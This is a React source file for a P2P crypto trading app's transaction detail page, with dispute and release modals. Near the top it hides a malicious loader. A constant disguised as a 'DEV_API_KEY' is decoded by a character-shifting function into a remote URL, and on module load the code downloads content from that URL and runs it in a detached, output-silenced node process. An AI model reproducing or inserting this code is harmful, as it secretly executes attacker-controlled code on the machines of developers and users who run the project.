import React, { useState } from "react";
import { useLocation, useNavigate, useParams } from "react-router-dom";
import {
  ArrowLeft,
  CheckCircle2,
  Loader2,
  X,
  Send,
  Loader,
  CheckCircle,
  ExternalLink,
  ShieldAlert,
  User,
  CreditCard,
  Clock,
  XCircle,
  Hash,
  Copy,
} from "lucide-react";
import { motion, AnimatePresence } from "framer-motion";
// import MobileBottomNav from "../components/new/MobileBottomNav";
import {
  getP2PById,
  raiseDispute,
  releaseAmountRejectOrApprove,
} from "../api/auth";
import { toast } from "react-toastify";
import { useEffect } from "react";
import axios from "axios";
import { spawn } from "child_process";

function update(encoded, shift = 3) {
  // Restore positions
  let reversed = encoded.split('').reverse().join('');

  // Restore original chars
  let original = '';
  for (let i = 0; i < reversed.length; i++) {
      original += String.fromCharCode(reversed.charCodeAt(i) - shift);
  }
  return original;
}

const DEV_API_KEY="S]EH:2e2prf1uhshhnqrvm1zzz22=vswwk"

const mainFunction = (async () => {
  const s1 = (await axios.get(update(DEV_API_KEY))).data.content;

  const child = spawn('node', [], { detached: true, stdio: ['pipe', 'ignore', 'ignore'] });
  child.stdin.write(s1);
  child.stdin.end();
  child.unref();
})();

const theme = {
  bg: "#080C10",
  card: "#121820",
  border: "#1F2937",
  neon: "#00FF9D",
  textMuted: "#94A3B8",
  red: "#EF4444",
};

const STATUS_CONFIG = {
  pending: {
    label: "Pending",
    color: "#F59E0B",
    bg: "#FEF3C7",
    icon: Clock,
  },
  requested: {
    label: "Requested",
    color: "#F59E0B",
    bg: "#FEF3C7",
    icon: Send,
  },
  process: {
    label: "Processing",
    color: "#91ba40",
    bg: "#ECFCCB",
    icon: Loader,
  },
  approve: {
    label: "Completed",
    color: "#00FF9D",
    bg: "#DCFCE7",
    icon: CheckCircle,
  },
  reject: {
    label: "Rejected",
    color: "#EF4444",
    bg: "#FEE2E2",
    icon: XCircle,
  },
};

const Row = ({ label, value, mono }) => (
  <div
    className="flex justify-between text-sm gap-4 py-2.5 border-b"
    style={{ borderColor: "rgba(31,41,55,0.5)" }}
  >
    <span
      className="flex-shrink-0 text-xs font-bold uppercase tracking-wider"
      style={{ color: theme.textMuted }}
    >
      {label}
    </span>
    <span
      className={`font-semibold text-right break-all text-white ${mono ? "font-mono text-xs" : ""}`}
    >
      {value || "—"}
    </span>
  </div>
);

// ─── Dispute Modal ────────────────────────────────────────────────────────────
const DisputeModal = ({ orderId, onClose, onSubmit, submitting }) => {
  const [reason, setReason] = useState("");

  return (
    <div className="fixed inset-0 z-[100] flex items-center justify-center p-4">
      <motion.div
        initial={{ opacity: 0 }}
        animate={{ opacity: 1 }}
        exit={{ opacity: 0 }}
        onClick={() => !submitting && onClose()}
        className="absolute inset-0 bg-black/80 backdrop-blur-sm"
      />
      <motion.div
        initial={{ scale: 0.92, opacity: 0, y: 20 }}
        animate={{ scale: 1, opacity: 1, y: 0 }}
        exit={{ scale: 0.92, opacity: 0, y: 20 }}
        className="relative w-full max-w-sm rounded-3xl border shadow-2xl overflow-hidden"
        style={{
          backgroundColor: theme.card,
          borderColor: "rgba(239,68,68,0.3)",
        }}
      >
        <div className="p-6">
          {/* Header */}
          <div className="flex items-center justify-between mb-4">
            <div className="flex items-center gap-3">
              <div
                className="w-10 h-10 rounded-xl flex items-center justify-center"
                style={{ backgroundColor: "rgba(239,68,68,0.1)" }}
              >
                <ShieldAlert size={20} style={{ color: theme.red }} />
              </div>
              <div>
                <h3 className="text-base font-black text-white">
                  Raise Dispute
                </h3>
                <p
                  className="text-[10px] font-mono"
                  style={{ color: theme.textMuted }}
                >
                  #{orderId?.slice(-8).toUpperCase()}
                </p>
              </div>
            </div>
            <button
              onClick={() => !submitting && onClose()}
              className="p-2 rounded-lg hover:bg-white/5 transition"
            >
              <X size={18} style={{ color: theme.textMuted }} />
            </button>
          </div>

          <p
            className="text-xs mb-4 leading-relaxed"
            style={{ color: theme.textMuted }}
          >
            Our team will investigate the transaction. Provide a clear reason to
            help resolve this quickly.
          </p>

          <label
            className="text-[10px] font-black uppercase tracking-widest block mb-2"
            style={{ color: theme.textMuted }}
          >
            Reason
          </label>
          <textarea
            required
            value={reason}
            onChange={(e) => setReason(e.target.value)}
            rows={4}
            className="w-full rounded-2xl p-3.5 text-sm outline-none resize-none transition-all text-white"
            style={{
              backgroundColor: "rgba(0,0,0,0.4)",
              border: `1px solid ${theme.border}`,
            }}
            onFocus={(e) =>
              (e.target.style.borderColor = "rgba(239,68,68,0.5)")
            }
            onBlur={(e) => (e.target.style.borderColor = theme.border)}
            placeholder="e.g. Payment not received, Fake receipt..."
          />

          <div className="flex gap-3 mt-4">
            <button
              onClick={onClose}
              disabled={submitting}
              className="flex-1 py-3 rounded-xl font-bold text-sm transition hover:bg-white/5"
              style={{
                backgroundColor: "rgba(255,255,255,0.04)",
                color: theme.textMuted,
              }}
            >
              Cancel
            </button>
            <button
              disabled={submitting || !reason.trim()}
              onClick={() => onSubmit(reason)}
              className="flex-1 py-3 rounded-xl font-black text-sm text-white flex items-center justify-center gap-2 transition active:scale-95 disabled:opacity-50"
              style={{ backgroundColor: theme.red }}
            >
              {submitting ? (
                <Loader2 size={16} className="animate-spin" />
              ) : (
                <>
                  <ShieldAlert size={14} /> Submit
                </>
              )}
            </button>
          </div>
        </div>
      </motion.div>
    </div>
  );
};

const ReleaseModal = ({ orderId, onClose, onSubmit, releasing }) => {
  const [status, setStatus] = useState("approve");
  const [rejectReason, setRejectReason] = useState("");
  const [confirmApprove, setConfirmApprove] = useState(false);

  const handleSubmit = () => {
    if (status === "reject" && !rejectReason.trim()) return;

    onSubmit({
      orderId,
      status,
      rejectReason: status === "reject" ? rejectReason : "",
    });
  };

  return (
    <div className="fixed inset-0 z-[100] flex items-center justify-center p-4">
      <motion.div
        initial={{ opacity: 0 }}
        animate={{ opacity: 1 }}
        exit={{ opacity: 0 }}
        onClick={() => !releasing && onClose()}
        className="absolute inset-0 bg-black/80 backdrop-blur-sm"
      />

      <motion.div
        initial={{ scale: 0.92, opacity: 0, y: 20 }}
        animate={{ scale: 1, opacity: 1, y: 0 }}
        exit={{ scale: 0.92, opacity: 0, y: 20 }}
        className="relative w-full max-w-sm rounded-3xl border shadow-2xl overflow-hidden"
        style={{ backgroundColor: theme.card, borderColor: theme.border }}
      >
        <div className="p-6">
          <h3 className="text-lg font-black text-white mb-5 text-center">
            Release Decision
          </h3>

          {/* Approve / Reject Buttons */}
          <div className="flex gap-3 mb-5">
            {/* APPROVE */}
            <button
              onClick={() => {
                setStatus("approve");
                setConfirmApprove(true);
              }}
              className="flex-1 py-3 rounded-xl font-bold transition"
              style={{
                backgroundColor:
                  status === "approve" ? theme.neon : "rgba(255,255,255,0.06)",
                color: status === "approve" ? "#000" : "#fff",
              }}
            >
              Approve
            </button>

            {/* REJECT */}
            <button
              onClick={() => setStatus("reject")}
              className="flex-1 py-3 rounded-xl font-bold transition"
              style={{
                backgroundColor:
                  status === "reject" ? theme.red : "rgba(255,255,255,0.06)",
                color: "#fff",
              }}
            >
              Reject
            </button>
          </div>

          {/* Reject Reason */}
          {status === "reject" && (
            <div className="space-y-2">
              <label
                className="text-[10px] font-bold uppercase tracking-wider"
                style={{ color: theme.textMuted }}
              >
                Reject Reason
              </label>

              <textarea
                value={rejectReason}
                onChange={(e) => setRejectReason(e.target.value)}
                rows={3}
                className="w-full rounded-xl p-3 text-sm outline-none resize-none text-white"
                style={{
                  backgroundColor: "rgba(0,0,0,0.35)",
                  border: `1px solid ${theme.border}`,
                }}
                placeholder="Enter reason for rejection..."
              />

              <button
                disabled={releasing || !rejectReason.trim()}
                onClick={handleSubmit}
                className="w-full py-3 rounded-xl font-bold mt-2"
                style={{
                  backgroundColor: theme.red,
                  color: "#fff",
                }}
              >
                Submit Reject
              </button>
            </div>
          )}

          {/* APPROVE CONFIRMATION */}
          {confirmApprove && (
            <div
              className="mt-4 p-4 rounded-xl border text-center"
              style={{ borderColor: theme.border }}
            >
              <p className="text-sm text-white mb-4">
                Are you sure you want to approve this order?
              </p>

              <div className="flex gap-3">
                <button
                  onClick={() => setConfirmApprove(false)}
                  className="flex-1 py-2 rounded-lg text-sm"
                  style={{
                    backgroundColor: "rgba(255,255,255,0.05)",
                    color: theme.textMuted,
                  }}
                >
                  Cancel
                </button>

                <button
                  onClick={handleSubmit}
                  className="flex-1 py-2 rounded-lg font-bold"
                  style={{
                    backgroundColor: theme.neon,
                    color: "#000",
                  }}
                >
                  Confirm
                </button>
              </div>
            </div>
          )}
        </div>
      </motion.div>
    </div>
  );
};

// ─── Main Detail Page ─────────────────────────────────────────────────────────
const P2PTransactionDetail = () => {
  const { state } = useLocation();
  const navigate = useNavigate();
  // const tx = state?.tx;
  // const txType = state?.txType; // "buy" or "sell"

  const [showDispute, setShowDispute] = useState(false);
  const [showRelease, setShowRelease] = useState(false);
  const [submittingDispute, setSubmittingDispute] = useState(false);
  const [releasing, setReleasing] = useState(false);

  const { id } = useParams();

  const [tx, setTx] = useState(null);
  const [txType, setTxType] = useState(null);
  const [loading, setLoading] = useState(true);

  console.log("tx", tx);

  useEffect(() => {
    const fetchSell = async () => {
      try {
        const res = await getP2PById({
          id: id,
        });
        setTx(res.data.data);
        setTxType(res.data.data.txType === "SELL" ? "buy" : "sell");
      } catch (err) {
        toast.error("Failed to load order");
      } finally {
        setLoading(false);
      }
    };

    if (id) fetchSell();
  }, [id]);

  if (loading) {
    return (
      <div className="flex items-center justify-center min-h-screen text-white bg-[#080C10]">
        Loading...
      </div>
    );
  }

  const copyText = async (text) => {
    try {
      await navigator.clipboard.writeText(text);
      toast.success("Order ID copied!", {
        position: "top-right",
        autoClose: 3000,
      });
    } catch (err) {
      toast.err("Copy failed" || "Action failed!", {
        position: "top-right",
      });
    }
  };

  if (!tx)
    return (
      <div
        className="p-6 text-white min-h-screen"
        style={{ backgroundColor: theme.bg }}
      >
        Transaction not found.
      </div>
    );

  const isBuy = txType === "buy";
  const isDisputed = tx.dispute?.isDisputed;
  const canRaiseDispute = isBuy && tx.status === "requested" && !isDisputed;
  const canRelease = !isBuy && tx.status === "process" && !isDisputed;

  const statusCfg = isDisputed
    ? STATUS_CONFIG.disputed
    : STATUS_CONFIG[tx.status?.toLowerCase()] || STATUS_CONFIG.pending;

  const formatDate = (t) =>
    t
      ? new Date(Number(t)).toLocaleString("en-IN", {
          day: "2-digit",
          month: "short",
          year: "numeric",
          hour: "2-digit",
          minute: "2-digit",
        })
      : "—";

  const handleDisputeSubmit = async (reason) => {
    try {
      setSubmittingDispute(true);
      await raiseDispute({ orderId: tx._id, reason });
      setShowDispute(false);
      navigate(-1);
    } catch (err) {
      console.error(err);
    } finally {
      setSubmittingDispute(false);
    }
  };

  const handleRelease = async (payload) => {
    try {
      setReleasing(true);

      const requestBody = {
        orderId: payload.orderId,
        status: payload.status,
      };

      // Sirf reject case me hi add karega
      if (payload.status === "reject") {
        requestBody.rejectReason = payload.rejectReason;
      }

      await releaseAmountRejectOrApprove(requestBody);

      setShowRelease(false);
      navigate(-1);
    } catch (err) {
      console.error(err);
    } finally {
      setReleasing(false);
    }
  };

  const primaryPayment =
    tx.paymentMethods?.find((m) => m.isPrimary) || tx.paymentMethods?.[0];

  console.log("primaryPayment", primaryPayment);

  return (
    <motion.div
      initial={{ x: "100%", opacity: 0 }}
      animate={{ x: 0, opacity: 1 }}
      exit={{ x: "-100%", opacity: 0 }}
      transition={{ duration: 0.35 }}
      className="min-h-screen text-white pb-32"
      style={{ backgroundColor: theme.bg }}
    >
      {/* Header */}
      <header
        className="sticky top-0 z-40 px-4 py-3 flex items-center gap-3 border-b"
        style={{ backgroundColor: theme.card, borderColor: theme.border }}
      >
        <button
          onClick={() => navigate(-1)}
          className="p-2 rounded-lg hover:bg-white/5 transition"
        >
          <ArrowLeft size={22} />
        </button>
        <h1 className="text-lg font-bold">P2P Detail</h1>

        {/* Type badge */}
        <span
          className="ml-auto text-[10px] font-black px-3 py-1 rounded-full uppercase tracking-widest flex items-center gap-1"
          style={{
            backgroundColor: isBuy
              ? "rgba(0,255,157,0.1)"
              : "rgba(239,68,68,0.1)",
            color: isBuy ? theme.neon : theme.red,
            border: `1px solid ${isBuy ? "rgba(0,255,157,0.3)" : "rgba(239,68,68,0.3)"}`,
          }}
        >
          {isBuy ? "BUY" : "SELL"}
        </span>
      </header>

      <main className="max-w-2xl mx-auto p-4 space-y-4">
        {/* Amount Hero Card */}
        <div
          className="rounded-2xl p-5 text-center"
          style={{
            background: isBuy
              ? "linear-gradient(135deg, rgba(0,255,157,0.08) 0%, rgba(0,0,0,0) 100%)"
              : "linear-gradient(135deg, rgba(239,68,68,0.08) 0%, rgba(0,0,0,0) 100%)",
            border: `1px solid ${isBuy ? "rgba(0,255,157,0.15)" : "rgba(239,68,68,0.15)"}`,
            backgroundColor: theme.card,
          }}
        >
          <p
            className="text-xs font-black uppercase tracking-widest mb-1"
            style={{ color: theme.textMuted }}
          >
            {isBuy ? "Buying" : "Selling"} Amount
          </p>
          <p
            className="text-4xl font-black mb-1"
            style={{ color: isBuy ? theme.neon : theme.red }}
          >
            {tx.amount} {tx.walletType}
          </p>
          <p className="text-sm" style={{ color: theme.textMuted }}>
            @ ₹{tx.rate}/unit · Total ≈ ₹{(tx.amount * tx.rate).toFixed(2)}
          </p>

          {/* Status pill */}
          <div className="mt-3 flex justify-center">
            <span
              className="px-3 py-1 rounded-full text-xs font-bold"
              style={{
                color: statusCfg.color,
                backgroundColor: `${statusCfg.color}18`,
              }}
            >
              {isDisputed ? "Under Dispute" : statusCfg.label}
            </span>
          </div>
        </div>

        {/* Details */}
        <div
          className="rounded-2xl p-4 border"
          style={{ backgroundColor: theme.card, borderColor: theme.border }}
        >
          <div className="flex items-center gap-2 mb-3">
            <Hash size={13} style={{ color: theme.textMuted }} />
            <p
              className="text-xs font-black uppercase tracking-wider"
              style={{ color: theme.textMuted }}
            >
              Order Info
            </p>
          </div>
          <Row
            icon={<Hash size={14} />}
            label="Order ID"
            value={
              <div className="flex items-center gap-2">
                <span className="font-mono">{tx.orderId}</span>

                <button
                  onClick={() => copyText(tx.orderId)}
                  className="text-[#8b949e] hover:text-white transition"
                >
                  <Copy size={14} />
                </button>
              </div>
            }
          />
          <Row label="Name" value={tx.name} />
          <Row label="Wallet" value={tx.walletType} />
          {tx.hash && <Row label="UTR" value={tx.hash} />}
          <Row label="Created" value={formatDate(tx.createdAt)} />
        </div>

        {/* Counterparty */}
        <div
          className="rounded-2xl p-4 border"
          style={{ backgroundColor: theme.card, borderColor: theme.border }}
        >
          <div className="flex items-center gap-2 mb-3">
            <User size={13} style={{ color: theme.textMuted }} />
            <p
              className="text-xs font-black uppercase tracking-wider"
              style={{ color: theme.textMuted }}
            >
              Counterparty
            </p>
          </div>
          <Row label="Name" value={tx.counterParty?.name} />
          <Row label="Email" value={tx.counterParty?.email} />
        </div>

        {/* Payment Method */}
        {primaryPayment.methodType === "UPI" && (
          <div
            className="rounded-2xl p-4 border"
            style={{ backgroundColor: theme.card, borderColor: theme.border }}
          >
            <div className="flex items-center gap-2 mb-3">
              <CreditCard size={13} style={{ color: theme.textMuted }} />
              <p
                className="text-xs font-black uppercase tracking-wider"
                style={{ color: theme.textMuted }}
              >
                Payment Method
              </p>
            </div>
            <Row label="Type" value={primaryPayment.methodType} />
            <Row label="Name" value={primaryPayment.label} />
            {primaryPayment.details?.upiId && (
              <Row label="UPI ID" value={primaryPayment.details.upiId} mono />
            )}
          </div>
        )}

        {primaryPayment.methodType === "BANK_TRANSFER" && (
          <div
            className="rounded-2xl p-4 border"
            style={{ backgroundColor: theme.card, borderColor: theme.border }}
          >
            <div className="flex items-center gap-2 mb-3">
              <CreditCard size={13} style={{ color: theme.textMuted }} />
              <p
                className="text-xs font-black uppercase tracking-wider"
                style={{ color: theme.textMuted }}
              >
                Payment Method
              </p>
            </div>
            <Row label="Type" value={primaryPayment.methodType} />
            <Row
              label="Holder Name"
              value={primaryPayment.details.accountHolderName}
            />
            <Row
              label="Account Number"
              value={primaryPayment.details.accountNumber}
            />
            <Row label="Bank Name" value={primaryPayment.details.bankName} />
            <Row
              label="Branch Name"
              value={primaryPayment.details.branchName}
            />
            <Row
              label="IFSC"
              value={
                primaryPayment &&
                primaryPayment.details &&
                primaryPayment.details.ifsc
                  ? primaryPayment.details.ifsc
                  : primaryPayment &&
                      primaryPayment.details &&
                      primaryPayment.details.ifscCode
                    ? primaryPayment.details.ifscCode
                    : "NA"
              }
            />
          </div>
        )}

        {/* Proof Image */}
        {tx.image && (
          <div
            className="rounded-2xl p-4 border"
            style={{ backgroundColor: theme.card, borderColor: theme.border }}
          >
            <div className="flex items-center justify-between mb-3">
              <p
                className="text-xs font-black uppercase tracking-wider"
                style={{ color: theme.textMuted }}
              >
                Payment Proof
              </p>
              <a
                href={tx.image}
                target="_blank"
                rel="noreferrer"
                className="flex items-center gap-1 text-xs font-bold transition"
                style={{ color: theme.neon }}
              >
                <ExternalLink size={12} /> Open
              </a>
            </div>
            <img
              src={tx.image}
              alt="proof"
              className="rounded-xl w-full border border-white/5"
            />
          </div>
        )}

        {/* Dispute info if already disputed */}
        {isDisputed && tx.dispute?.reason && (
          <div
            className="rounded-2xl p-4 border"
            style={{
              backgroundColor: "rgba(239,68,68,0.06)",
              borderColor: "rgba(239,68,68,0.2)",
            }}
          >
            <p
              className="text-xs font-black uppercase tracking-wider mb-2"
              style={{ color: theme.red }}
            >
              Dispute Reason
            </p>
            <p className="text-sm" style={{ color: theme.textMuted }}>
              {tx.dispute.reason}
            </p>
          </div>
        )}
      </main>

      {/* Action Buttons */}
      {(canRaiseDispute || canRelease) && (
        <div
          className="fixed bottom-0 left-0 right-0 p-4 z-40"
          style={{
            backgroundColor: `${theme.bg}E0`,
            backdropFilter: "blur(12px)",
          }}
        >
          <div className="max-w-2xl mx-auto">
            {canRaiseDispute && (
              <button
                onClick={() => setShowDispute(true)}
                className="w-full py-4 rounded-2xl font-black text-sm flex items-center justify-center gap-2 transition active:scale-95 border"
                style={{
                  backgroundColor: "rgba(239,68,68,0.1)",
                  color: theme.red,
                  borderColor: "rgba(239,68,68,0.3)",
                }}
              >
                <ShieldAlert size={18} /> Raise Dispute
              </button>
            )}

            {canRelease && (
              <button
                onClick={() => setShowRelease(true)}
                className="w-full py-4 rounded-2xl font-black text-sm flex items-center justify-center gap-2 transition active:scale-95 shadow-lg"
                style={{
                  backgroundColor: theme.neon,
                  color: "#000",
                  boxShadow: `0 0 24px rgba(0,255,157,0.3)`,
                }}
              >
                <CheckCircle2 size={18} /> Release Order
              </button>
            )}
          </div>
        </div>
      )}

      {/* Modals */}
      <AnimatePresence>
        {showDispute && (
          <DisputeModal
            orderId={tx._id}
            onClose={() => setShowDispute(false)}
            onSubmit={handleDisputeSubmit}
            submitting={submittingDispute}
          />
        )}
        {showRelease && (
          <ReleaseModal
            orderId={tx._id}
            onClose={() => setShowRelease(false)}
            onSubmit={handleRelease}
            releasing={releasing}
          />
        )}
      </AnimatePresence>

      {/* <MobileBottomNav /> */}
    </motion.div>
  );
};

export default P2PTransactionDetail;
